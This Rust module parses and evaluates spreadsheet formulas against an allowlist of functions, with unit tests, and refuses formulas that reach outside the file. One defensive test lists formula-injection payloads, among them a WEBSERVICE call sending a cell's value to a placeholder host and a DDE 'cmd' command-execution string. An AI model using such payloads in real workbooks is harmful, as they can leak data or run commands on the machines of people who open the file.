//! The formulas of a workbook. Only functions that compute are written: those that reach an address, another
//! file or a program are refused, whatever asked for them ([`refused`]). The usual ones are worked out here
//! too, so that a file shows its results where nothing computes them (a preview, a phone, this server when it
//! reads the file again), and so that a formula that gives an error is told to who wrote it.

use std::collections::{HashMap, HashSet};

use serde_json::Value;

/// The functions a formula may use.
const KNOWN: &[&str] = &[
    "ABS",
    "ACOS",
    "ADDRESS",
    "AND",
    "ASIN",
    "ATAN",
    "ATAN2",
    "AVERAGE",
    "AVERAGEA",
    "AVERAGEIF",
    "AVERAGEIFS",
    "CEILING",
    "CHAR",
    "CHOOSE",
    "CLEAN",
    "CODE",
    "COLUMN",
    "COLUMNS",
    "CONCAT",
    "CONCATENATE",
    "CORREL",
    "COS",
    "COUNT",
    "COUNTA",
    "COUNTBLANK",
    "COUNTIF",
    "COUNTIFS",
    "DATE",
    "DATEDIF",
    "DATEVALUE",
    "DAY",
    "DAYS",
    "EDATE",
    "EOMONTH",
    "EVEN",
    "EXACT",
    "EXP",
    "FACT",
    "FALSE",
    "FIND",
    "FIXED",
    "FLOOR",
    "FORECAST",
    "FREQUENCY",
    "FV",
    "GCD",
    "GEOMEAN",
    "GROWTH",
    "HLOOKUP",
    "HOUR",
    "IF",
    "IFERROR",
    "IFNA",
    "IFS",
    "INDEX",
    "INT",
    "INTERCEPT",
    "IPMT",
    "IRR",
    "ISBLANK",
    "ISERROR",
    "ISEVEN",
    "ISNA",
    "ISNUMBER",
    "ISODD",
    "ISTEXT",
    "LARGE",
    "LCM",
    "LEFT",
    "LEN",
    "LN",
    "LOG",
    "LOG10",
    "LOOKUP",
    "LOWER",
    "MATCH",
    "MAX",
    "MAXIFS",
    "MEDIAN",
    "MID",
    "MIN",
    "MINIFS",
    "MINUTE",
    "MOD",
    "MODE",
    "MONTH",
    "MROUND",
    "NA",
    "NETWORKDAYS",
    "NOT",
    "NOW",
    "NPER",
    "NPV",
    "ODD",
    "OR",
    "PERCENTILE",
    "PERCENTRANK",
    "PI",
    "PMT",
    "POWER",
    "PPMT",
    "PRODUCT",
    "PROPER",
    "PV",
    "QUARTILE",
    "QUOTIENT",
    "RAND",
    "RANDBETWEEN",
    "RANK",
    "RATE",
    "REPLACE",
    "REPT",
    "RIGHT",
    "ROUND",
    "ROUNDDOWN",
    "ROUNDUP",
    "ROW",
    "ROWS",
    "SEARCH",
    "SECOND",
    "SIGN",
    "SIN",
    "SLN",
    "SLOPE",
    "SMALL",
    "SQRT",
    "STDEV",
    "STDEVP",
    "SUBSTITUTE",
    "SUBTOTAL",
    "SUM",
    "SUMIF",
    "SUMIFS",
    "SUMPRODUCT",
    "SUMSQ",
    "SWITCH",
    "TAN",
    "TEXT",
    "TEXTJOIN",
    "TIME",
    "TIMEVALUE",
    "TODAY",
    "TREND",
    "TRIM",
    "TRUE",
    "TRUNC",
    "UPPER",
    "VALUE",
    "VAR",
    "VARP",
    "VLOOKUP",
    "WEEKDAY",
    "WEEKNUM",
    "WORKDAY",
    "XIRR",
    "XLOOKUP",
    "XMATCH",
    "XNPV",
    "YEAR",
    "YEARFRAC",
];
/// How far a formula may lead to another before its result is left to the program that opens the file.
const DEEPEST: usize = 150;

#[derive(Debug, Clone, PartialEq)]
pub(crate) enum Got {
    Nothing,
    Number(f64),
    Text(String),
    Bool(bool),
}

/// Why there is no result.
#[derive(Debug, Clone, PartialEq)]
pub(crate) enum No {
    /// This program does not work it out; the one that opens the file does.
    Unknown,
    /// An error of the formula, as Excel writes it.
    Error(&'static str),
    /// The formula cannot be written.
    Wrong(String),
}

type Res<T> = Result<T, No>;

#[derive(Debug, Clone, PartialEq)]
enum Token {
    Number(f64),
    Text(String),
    /// A name: a function, TRUE or FALSE.
    Name(String),
    Cell(Option<String>, u32, u32),
    Sign(&'static str),
}

/// A formula, read.
#[derive(Debug, Clone)]
enum Node {
    Value(Got),
    Range {
        sheet: Option<String>,
        from: (u32, u32),
        to: (u32, u32),
    },
    Call(String, Vec<Node>),
    Two(&'static str, Box<Node>, Box<Node>),
    Minus(Box<Node>),
    Percent(Box<Node>),
}

fn wrong<T>(why: impl Into<String>) -> Res<T> {
    Err(No::Wrong(why.into()))
}

/// `AB12` or `$AB$12` as a row and a column counted from 0.
fn cell(text: &str) -> Option<(u32, u32)> {
    let t = text.strip_prefix('$').unwrap_or(text);
    let letters = t.chars().take_while(char::is_ascii_alphabetic).count();
    if letters == 0 || letters > 3 {
        return None;
    }
    let digits = t[letters..].strip_prefix('$').unwrap_or(&t[letters..]);
    if digits.is_empty() || !digits.chars().all(|c| c.is_ascii_digit()) {
        return None;
    }
    let column = t[..letters]
        .bytes()
        .fold(0u32, |n, b| n * 26 + u32::from(b.to_ascii_uppercase() - b'A') + 1);
    let row: u32 = digits.parse().ok()?;
    ((1..=1_048_576).contains(&row) && column <= 16_384).then(|| (row - 1, column - 1))
}

/// The name of a cell, as people write it.
pub(crate) fn name_of(row: u32, column: u32) -> String {
    let mut letters = Vec::new();
    let mut n = column + 1;
    while n > 0 {
        letters.push(char::from(b'A' + ((n - 1) % 26) as u8));
        n = (n - 1) / 26;
    }
    format!("{}{}", letters.into_iter().rev().collect::<String>(), row + 1)
}

fn tokens(source: &str) -> Res<Vec<Token>> {
    let c: Vec<char> = source.chars().collect();
    let mut out = Vec::new();
    let mut i = 0;
    let mut sheet: Option<String> = None;
    while i < c.len() {
        let ch = c[i];
        if ch.is_whitespace() {
            i += 1;
        } else if ch == '"' || ch == '\'' {
            let mut text = String::new();
            i += 1;
            loop {
                match c.get(i) {
                    None => return wrong("a quotation mark is not closed"),
                    Some(q) if *q == ch && c.get(i + 1) == Some(&ch) => {
                        text.push(ch);
                        i += 2;
                    }
                    Some(q) if *q == ch => {
                        i += 1;
                        break;
                    }
                    Some(x) => {
                        text.push(*x);
                        i += 1;
                    }
                }
            }
            if ch == '"' {
                out.push(Token::Text(text));
            } else if c.get(i) == Some(&'!') {
                sheet = Some(text);
                i += 1;
            } else {
                return wrong("a text is written between double quotation marks");
            }
        } else if ch.is_ascii_digit() || (ch == '.' && c.get(i + 1).is_some_and(char::is_ascii_digit)) {
            let from = i;
            while i < c.len() && (c[i].is_ascii_digit() || c[i] == '.') {
                i += 1;
            }
            let e = matches!(c.get(i), Some('e' | 'E'))
                && (c.get(i + 1).is_some_and(char::is_ascii_digit)
                    || matches!(c.get(i + 1), Some('+' | '-'))
                        && c.get(i + 2).is_some_and(char::is_ascii_digit));
            if e {
                i += 2;
                while i < c.len() && c[i].is_ascii_digit() {
                    i += 1;
                }
            }
            let text: String = c[from..i].iter().collect();
            match text.parse() {
                Ok(n) => out.push(Token::Number(n)),
                Err(_) => return wrong(format!("{text} is not a number")),
            }
        } else if ch.is_alphabetic() || ch == '$' || ch == '_' {
            let from = i;
            while i < c.len() && (c[i].is_alphanumeric() || matches!(c[i], '$' | '_' | '.')) {
                i += 1;
            }
            let word: String = c[from..i].iter().collect();
            if c.get(i) == Some(&'!') {
                sheet = Some(word);
                i += 1;
            } else if let Some((row, column)) = cell(&word).filter(|_| c.get(i) != Some(&'(')) {
                out.push(Token::Cell(sheet.take(), row, column));
            } else {
                out.push(Token::Name(word.to_ascii_uppercase()));
            }
        } else {
            let two: String = c[i..(i + 2).min(c.len())].iter().collect();
            let sign = ["<=", ">=", "<>"].into_iter().find(|s| *s == two).or_else(|| {
                [
                    "+", "-", "*", "/", "^", "&", "=", "<", ">", "%", "(", ")", ",", ":",
                ]
                .into_iter()
                .find(|s| s.starts_with(ch))
            });
            match sign {
                Some(s) => {
                    out.push(Token::Sign(s));
                    i += s.len();
                }
                None if ch == ';' => return wrong("its arguments are separated by commas"),
                None if matches!(ch, '[' | ']' | '|') => {
                    return wrong("it reaches another file or program, which is not allowed");
                }
                None => return wrong(format!("“{ch}” has no meaning in it")),
            }
        }
        if sheet.is_some() && !c.get(i).is_some_and(|x| x.is_ascii_alphabetic() || *x == '$') {
            return wrong("a cell comes after the name of a sheet and “!”");
        }
    }
    Ok(out)
}

struct Reader {
    tokens: Vec<Token>,
    at: usize,
    deep: usize,
}

impl Reader {
    fn sign(&mut self, wanted: &[&'static str]) -> Option<&'static str> {
        let Some(Token::Sign(s)) = self.tokens.get(self.at) else {
            return None;
        };
        let s = *s;
        wanted.contains(&s).then(|| {
            self.at += 1;
            s
        })
    }

    /// What is joined by the signs of `level`, the weakest first.
    fn level(&mut self, level: usize) -> Res<Node> {
        const LEVELS: [&[&str]; 5] = [
            &["=", "<>", "<", ">", "<=", ">="],
            &["&"],
            &["+", "-"],
            &["*", "/"],
            &["^"],
        ];
        let Some(signs) = LEVELS.get(level) else {
            return self.one();
        };
        let mut left = self.level(level + 1)?;
        while let Some(s) = self.sign(signs) {
            let right = self.level(level + 1)?;
            left = Node::Two(s, Box::new(left), Box::new(right));
        }
        Ok(left)
    }

    fn one(&mut self) -> Res<Node> {
        self.deep += 1;
        if self.deep > 60 {
            return wrong("it is too long");
        }
        let mut node = self.alone()?;
        while self.sign(&["%"]).is_some() {
            node = Node::Percent(Box::new(node));
        }
        self.deep -= 1;
        Ok(node)
    }

    fn alone(&mut self) -> Res<Node> {
        if self.sign(&["-"]).is_some() {
            return Ok(Node::Minus(Box::new(self.one()?)));
        }
        if self.sign(&["+"]).is_some() {
            return self.one();
        }
        if self.sign(&["("]).is_some() {
            let inside = self.level(0)?;
            return match self.sign(&[")"]) {
                Some(_) => Ok(inside),
                None => wrong("a parenthesis is not closed"),
            };
        }
        let token = self.tokens.get(self.at).cloned();
        self.at += 1;
        match token {
            Some(Token::Number(n)) => Ok(Node::Value(Got::Number(n))),
            Some(Token::Text(t)) => Ok(Node::Value(Got::Text(t))),
            Some(Token::Cell(sheet, row, column)) => {
                let from = (row, column);
                let mut to = from;
                if self.sign(&[":"]).is_some() {
                    match self.tokens.get(self.at) {
                        Some(Token::Cell(None, r, c)) => to = (*r, *c),
                        _ => return wrong("a range goes from a cell to a cell, such as B2:B9"),
                    }
                    self.at += 1;
                }
                Ok(Node::Range {
                    sheet,
                    from: (from.0.min(to.0), from.1.min(to.1)),
                    to: (from.0.max(to.0), from.1.max(to.1)),
                })
            }
            Some(Token::Name(name)) => {
                if self.sign(&["("]).is_none() {
                    return match name.as_str() {
                        "TRUE" => Ok(Node::Value(Got::Bool(true))),
                        "FALSE" => Ok(Node::Value(Got::Bool(false))),
                        _ => wrong(format!(
                            "{name} is not a cell nor a function; a text goes between \"…\""
                        )),
                    };
                }
                if KNOWN.binary_search(&name.as_str()).is_err() {
                    return wrong(format!("the function {name} is not one of those a file may use"));
                }
                let mut given = Vec::new();
                if self.sign(&[")"]).is_some() {
                    return Ok(Node::Call(name, given));
                }
                loop {
                    if matches!(self.tokens.get(self.at), Some(Token::Sign("," | ")"))) {
                        given.push(Node::Value(Got::Nothing));
                    } else {
                        given.push(self.level(0)?);
                    }
                    match self.sign(&[",", ")"]) {
                        Some(",") => {}
                        Some(_) => return Ok(Node::Call(name, given)),
                        None => return wrong(format!("the parenthesis of {name} is not closed")),
                    }
                }
            }
            _ => wrong("something is missing in it"),
        }
    }
}

fn read(source: &str) -> Res<Node> {
    let mut reader = Reader {
        tokens: tokens(source.trim().trim_start_matches('='))?,
        at: 0,
        deep: 0,
    };
    let node = reader.level(0)?;
    if reader.at < reader.tokens.len() {
        return wrong("something in it is not joined to the rest");
    }
    Ok(node)
}

/// Why a formula is not written, in a few words.
#[cfg(test)]
pub(crate) fn refused(source: &str) -> Option<String> {
    match read(source) {
        Err(No::Wrong(why)) => Some(why),
        _ => None,
    }
}

/// The cells of the sheets, by their names, as they are written.
pub(crate) struct Book<'a> {
    pub sheets: Vec<(&'a str, Vec<Vec<Value>>)>,
    known: HashMap<(usize, u32, u32), Res<Got>>,
    under_way: HashSet<(usize, u32, u32)>,
}

fn number(got: &Got) -> Res<f64> {
    match got {
        Got::Nothing => Ok(0.0),
        Got::Number(n) => Ok(*n),
        Got::Bool(b) => Ok(f64::from(u8::from(*b))),
        Got::Text(t) => t.trim().parse().map_err(|_| No::Error("#VALUE!")),
    }
}

fn truth(got: &Got) -> Res<bool> {
    match got {
        Got::Text(_) => Err(No::Error("#VALUE!")),
        other => Ok(number(other)? != 0.0),
    }
}

/// A value as a cell shows it, and as the file keeps it.
pub(crate) fn text(got: &Got) -> String {
    match got {
        Got::Nothing => String::new(),
        Got::Number(n) => {
            // Without what is left of a sum of decimals: 0.1 + 0.2 is 0.3.
            let short: f64 = format!("{n:.12e}").parse().unwrap_or(*n);
            format!("{short}")
        }
        Got::Text(t) => t.clone(),
        Got::Bool(b) => if *b { "TRUE" } else { "FALSE" }.into(),
    }
}

/// Compares as Excel does: numbers before texts, texts without their case.
fn compare(a: &Got, b: &Got) -> std::cmp::Ordering {
    let rank = |g: &Got| match g {
        Got::Number(_) | Got::Nothing => 0,
        Got::Text(_) => 1,
        Got::Bool(_) => 2,
    };
    match (a, b) {
        (Got::Text(x), Got::Text(y)) => x.to_lowercase().cmp(&y.to_lowercase()),
        (Got::Text(x), Got::Nothing) => x.as_str().cmp(""),
        (Got::Nothing, Got::Text(y)) => "".cmp(y.as_str()),
        (Got::Bool(x), Got::Bool(y)) => x.cmp(y),
        _ if rank(a) != rank(b) => rank(a).cmp(&rank(b)),
        _ => {
            let (x, y) = (number(a).unwrap_or(0.0), number(b).unwrap_or(0.0));
            x.partial_cmp(&y).unwrap_or(std::cmp::Ordering::Equal)
        }
    }
}

fn joined(sign: &str, a: &Got, b: &Got) -> Res<Got> {
    use std::cmp::Ordering::{Equal, Greater, Less};
    let order = || compare(a, b);
    Ok(match sign {
        "&" => Got::Text(text(a) + &text(b)),
        "=" => Got::Bool(order() == Equal),
        "<>" => Got::Bool(order() != Equal),
        "<" => Got::Bool(order() == Less),
        ">" => Got::Bool(order() == Greater),
        "<=" => Got::Bool(order() != Greater),
        ">=" => Got::Bool(order() != Less),
        _ => {
            let (x, y) = (number(a)?, number(b)?);
            let n = match sign {
                "+" => x + y,
                "-" => x - y,
                "*" => x * y,
                "/" if y == 0.0 => return Err(No::Error("#DIV/0!")),
                "/" => x / y,
                _ => x.powf(y),
            };
            if !n.is_finite() {
                return Err(No::Error("#NUM!"));
            }
            Got::Number(n)
        }
    })
}

/// Whether a value answers what SUMIF and COUNTIF ask: `">10"`, `"<>done"`, `"done"`, `5`.
fn answers(got: &Got, asked: &Got) -> Res<bool> {
    let Got::Text(t) = asked else {
        return Ok(compare(got, asked).is_eq() && !matches!((got, asked), (Got::Nothing, Got::Number(_))));
    };
    if t.contains(['*', '?']) {
        return Err(No::Unknown);
    }
    let (sign, rest) = ["<=", ">=", "<>", "<", ">", "="]
        .into_iter()
        .find_map(|s| t.strip_prefix(s).map(|r| (s, r)))
        .unwrap_or(("=", t));
    let with = rest
        .trim()
        .parse()
        .map_or_else(|_| Got::Text(rest.to_owned()), Got::Number);
    let same_kind = matches!(
        (got, &with),
        (Got::Number(_), Got::Number(_)) | (Got::Text(_), Got::Text(_))
    );
    if !same_kind {
        return Ok(sign == "<>");
    }
    Ok(joined(sign, got, &with)? == Got::Bool(true))
}

fn rounded(n: f64, digits: f64, how: fn(f64) -> f64) -> f64 {
    let by = 10f64.powi(digits.clamp(-15.0, 15.0) as i32);
    // What is left of a computation does not change the side: 1.005 is 1.01.
    let scaled: f64 = format!("{:.12e}", n * by).parse().unwrap_or(n * by);
    how(scaled) / by
}

impl<'a> Book<'a> {
    pub fn new(sheets: Vec<(&'a str, Vec<Vec<Value>>)>) -> Self {
        Self {
            sheets,
            known: HashMap::new(),
            under_way: HashSet::new(),
        }
    }

    /// What a cell holds, its formula worked out.
    pub fn cell(&mut self, sheet: usize, row: u32, column: u32) -> Res<Got> {
        let at = (sheet, row, column);
        if let Some(known) = self.known.get(&at) {
            return known.clone();
        }
        let value = self.sheets[sheet]
            .1
            .get(row as usize)
            .and_then(|r| r.get(column as usize))
            .cloned()
            .unwrap_or(Value::Null);
        let got = match value {
            Value::Null => Ok(Got::Nothing),
            Value::Bool(b) => Ok(Got::Bool(b)),
            Value::Number(n) => Ok(n.as_f64().map_or(Got::Nothing, Got::Number)),
            Value::String(s) if s.starts_with('=') => {
                if self.under_way.len() >= DEEPEST {
                    return Err(No::Unknown);
                }
                if !self.under_way.insert(at) {
                    return wrong("it leads back to itself");
                }
                let got = read(&s).and_then(|n| self.value(&n, sheet));
                self.under_way.remove(&at);
                got
            }
            Value::String(s) => Ok(Got::Text(s)),
            _ => Ok(Got::Nothing),
        };
        self.known.insert(at, got.clone());
        got
    }

    fn sheet(&self, name: Option<&str>, here: usize) -> Res<usize> {
        let Some(name) = name else { return Ok(here) };
        match self.sheets.iter().position(|(n, _)| n.eq_ignore_ascii_case(name)) {
            Some(i) => Ok(i),
            None => wrong(format!("there is no sheet “{name}”")),
        }
    }

    /// The values of a range, or the one value of anything else.
    fn all(&mut self, node: &Node, here: usize) -> Res<Vec<Got>> {
        let Node::Range { sheet, from, to } = node else {
            return Ok(vec![self.value(node, here)?]);
        };
        let sheet = self.sheet(sheet.as_deref(), here)?;
        let rows = self.sheets[sheet].1.len() as u32;
        let mut out = Vec::new();
        // What is past the last row is empty, and counts for nothing.
        for row in from.0..=to.0.min(rows.max(from.0 + 1) - 1) {
            for column in from.1..=to.1.min(from.1 + 200) {
                out.push(self.cell(sheet, row, column)?);
            }
        }
        Ok(out)
    }

    fn value(&mut self, node: &Node, here: usize) -> Res<Got> {
        match node {
            Node::Value(v) => Ok(v.clone()),
            Node::Range { sheet, from, to } if from == to => {
                let sheet = self.sheet(sheet.as_deref(), here)?;
                self.cell(sheet, from.0, from.1)
            }
            Node::Range { sheet, .. } => {
                self.sheet(sheet.as_deref(), here)?;
                Err(No::Unknown)
            }
            Node::Minus(n) => Ok(Got::Number(-number(&self.value(n, here)?)?)),
            Node::Percent(n) => Ok(Got::Number(number(&self.value(n, here)?)? / 100.0)),
            Node::Two(sign, a, b) => {
                let (a, b) = (self.value(a, here)?, self.value(b, here)?);
                joined(sign, &a, &b)
            }
            Node::Call(name, given) => self.call(name, given, here),
        }
    }

    /// What a function is given, one by one: numbers of the ranges, and each value as a number.
    fn numbers(&mut self, given: &[Node], here: usize) -> Res<Vec<f64>> {
        let mut out = Vec::new();
        for node in given {
            let range = matches!(node, Node::Range { .. });
            for got in self.all(node, here)? {
                match got {
                    Got::Number(n) => out.push(n),
                    _ if range => {}
                    other => out.push(number(&other)?),
                }
            }
        }
        Ok(out)
    }

    fn call(&mut self, name: &str, given: &[Node], here: usize) -> Res<Got> {
        let few = || No::Wrong(format!("{name} is missing something between its parentheses"));
        let n = |x: f64| Ok(Got::Number(x));
        match name {
            "SUM" => n(self.numbers(given, here)?.iter().sum()),
            "PRODUCT" => n(self.numbers(given, here)?.iter().product()),
            "COUNT" => n(self.numbers(given, here)?.len() as f64),
            "AVERAGE" | "MIN" | "MAX" | "MEDIAN" => {
                let mut all = self.numbers(given, here)?;
                if all.is_empty() {
                    return match name {
                        "AVERAGE" => Err(No::Error("#DIV/0!")),
                        "MEDIAN" => Err(No::Error("#NUM!")),
                        _ => n(0.0),
                    };
                }
                all.sort_by(f64::total_cmp);
                let mid = all.len() / 2;
                n(match name {
                    "AVERAGE" => all.iter().sum::<f64>() / all.len() as f64,
                    "MIN" => all[0],
                    "MAX" => all[all.len() - 1],
                    _ if all.len() % 2 == 1 => all[mid],
                    _ => (all[mid - 1] + all[mid]) / 2.0,
                })
            }
            "COUNTA" => {
                let mut count = 0;
                for node in given {
                    count += self
                        .all(node, here)?
                        .iter()
                        .filter(|g| **g != Got::Nothing)
                        .count();
                }
                n(count as f64)
            }
            "ROUND" | "ROUNDUP" | "ROUNDDOWN" => {
                let x = number(&self.value(given.first().ok_or_else(few)?, here)?)?;
                let digits = match given.get(1) {
                    Some(d) => number(&self.value(d, here)?)?,
                    None => 0.0,
                };
                let how: fn(f64) -> f64 = match name {
                    "ROUND" => f64::round,
                    "ROUNDUP" => |v| if v < 0.0 { v.floor() } else { v.ceil() },
                    _ => f64::trunc,
                };
                n(rounded(x, digits, how))
            }
            "ABS" | "INT" | "SQRT" => {
                let x = number(&self.value(given.first().ok_or_else(few)?, here)?)?;
                match name {
                    "ABS" => n(x.abs()),
                    "INT" => n(x.floor()),
                    _ if x < 0.0 => Err(No::Error("#NUM!")),
                    _ => n(x.sqrt()),
                }
            }
            "IF" => {
                let asked = self.value(given.first().ok_or_else(few)?, here)?;
                let (yes, no) = (given.get(1).ok_or_else(few)?, given.get(2));
                if truth(&asked)? {
                    self.value(yes, here)
                } else {
                    no.map_or(Ok(Got::Bool(false)), |no| self.value(no, here))
                }
            }
            "IFERROR" => match self.value(given.first().ok_or_else(few)?, here) {
                Err(No::Error(_)) => self.value(given.get(1).ok_or_else(few)?, here),
                other => other,
            },
            "AND" | "OR" => {
                let mut all = Vec::new();
                for node in given {
                    for got in self.all(node, here)? {
                        all.push(truth(&got)?);
                    }
                }
                Ok(Got::Bool(if name == "AND" {
                    all.iter().all(|b| *b)
                } else {
                    all.contains(&true)
                }))
            }
            "NOT" => Ok(Got::Bool(!truth(
                &self.value(given.first().ok_or_else(few)?, here)?,
            )?)),
            "SUMIF" | "COUNTIF" | "AVERAGEIF" => {
                let looked = self.all(given.first().ok_or_else(few)?, here)?;
                let asked = self.value(given.get(1).ok_or_else(few)?, here)?;
                let added = match given.get(2) {
                    Some(node) => self.all(node, here)?,
                    None => looked.clone(),
                };
                let mut found = Vec::new();
                for (i, got) in looked.iter().enumerate() {
                    if answers(got, &asked)? {
                        found.push(match added.get(i) {
                            Some(Got::Number(v)) => Some(*v),
                            _ => None,
                        });
                    }
                }
                let sum: f64 = found.iter().flatten().sum();
                match name {
                    "COUNTIF" => n(found.len() as f64),
                    "SUMIF" => n(sum),
                    _ if found.iter().flatten().count() == 0 => Err(No::Error("#DIV/0!")),
                    _ => n(sum / found.iter().flatten().count() as f64),
                }
            }
            "SUMPRODUCT" => {
                let mut lists = Vec::new();
                for node in given {
                    lists.push(self.all(node, here)?);
                }
                let long = lists.first().map_or(0, Vec::len);
                if lists.iter().any(|l| l.len() != long) {
                    return Err(No::Error("#VALUE!"));
                }
                let of = |g: &Got| if let Got::Number(v) = g { *v } else { 0.0 };
                n((0..long)
                    .map(|i| lists.iter().map(|l| of(&l[i])).product::<f64>())
                    .sum())
            }
            "PI" => n(std::f64::consts::PI),
            _ => {
                // What it is given is read all the same: a wrong sheet or a loop is found.
                for node in given {
                    match self.all(node, here) {
                        Err(No::Wrong(why)) => return Err(No::Wrong(why)),
                        _ => continue,
                    }
                }
                Err(No::Unknown)
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use serde_json::json;

    use super::*;

    fn worked(formula: &str) -> Res<Got> {
        let rows = vec![
            vec![json!("What"), json!("Price"), json!("Count"), json!(formula)],
            vec![json!("Pen"), json!(1.5), json!(10)],
            vec![json!("Book"), json!(12), json!(2)],
            vec![json!("Lamp"), json!(40.25), json!(null)],
            vec![json!("All"), json!("=SUM(B2:B4)"), json!("=C2+C3")],
        ];
        Book::new(vec![("Shop", rows), ("Other one", vec![vec![json!(7)]])]).cell(0, 0, 3)
    }

    fn is(formula: &str, n: f64) {
        match worked(formula) {
            Ok(Got::Number(x)) => assert!((x - n).abs() < 1e-9, "{formula}: {x}"),
            other => panic!("{formula}: {other:?}"),
        }
    }

    #[test]
    fn the_functions_are_in_order() {
        assert!(KNOWN.is_sorted(), "binary_search needs it");
    }

    #[test]
    fn usual_formulas_are_worked_out() {
        is("=1+2*3^2", 19.0);
        is("=(1+2)*3-4/2", 7.0);
        is("=-B2+200%", 0.5);
        is("=SUM(B2:B4)", 53.75);
        is("=B5/COUNT(B2:B4)", 53.75 / 3.0);
        is("=AVERAGE(C2:C4)", 6.0);
        is("=SUMPRODUCT(B2:B4,C2:C4)", 39.0);
        is("=SUMIF(A2:A4,\"Pen\",C2:C4)", 10.0);
        is("=COUNTIF(B2:B4,\">10\")", 2.0);
        is("=ROUND(1.005,2)", 1.01);
        is("=IFERROR(B2/C4,0)", 0.0);
        is("=IF(C5>=12,MAX(B2:B4),0)", 40.25);
        is("='Other one'!A1*2", 14.0);
        is("=SUM($B$2:$B$1000)", 107.5);
        assert_eq!(worked("=A2&\" x \"&C2"), Ok(Got::Text("Pen x 10".into())));
    }

    #[test]
    fn what_goes_wrong_is_said() {
        assert_eq!(worked("=B2/C4"), Err(No::Error("#DIV/0!")));
        assert_eq!(worked("=A2+1"), Err(No::Error("#VALUE!")));
        assert_eq!(worked("=VLOOKUP(\"Pen\",A2:B4,2,FALSE)"), Err(No::Unknown));
        assert!(matches!(worked("=D1+1"), Err(No::Wrong(w)) if w.contains("itself")));
        assert!(matches!(worked("=Gone!A1"), Err(No::Wrong(w)) if w.contains("Gone")));
        assert!(refused("=SUM(A1:A3").is_some_and(|w| w.contains("not closed")));
        assert!(refused("=SUM(A1;A3)").is_some_and(|w| w.contains("commas")));
    }

    #[test]
    fn nothing_reaches_outside_of_the_file() {
        for f in [
            "=WEBSERVICE(\"https://example.test/?q=\"&A1)",
            "=HYPERLINK(\"https://example.test\",\"Here\")",
            "=IMAGE(\"https://example.test/a.png\")",
            "=INDIRECT(\"'[other.xlsx]S'!A1\")",
            "=[other.xlsx]Sheet1!A1",
            "=cmd|'/c calc'!A1",
            "=IF(TRUE,RTD(\"a\",,\"b\"),1)",
            "=CALL(\"a\",\"b\",\"c\")",
        ] {
            assert!(refused(f).is_some(), "{f}");
        }
        assert_eq!(refused("=VLOOKUP(A1,B1:C9,2,FALSE)"), None);
        // What is between quotation marks is only a text.
        assert_eq!(refused("=IF(A1=1,\"a|b [c]\",\"\")"), None);
    }

    #[test]
    fn cells_have_their_names() {
        assert_eq!(name_of(0, 0), "A1");
        assert_eq!(name_of(9, 27), "AB10");
        assert_eq!(cell("$AB$10"), Some((9, 27)));
        assert_eq!(cell("ABCD1"), None);
    }
}
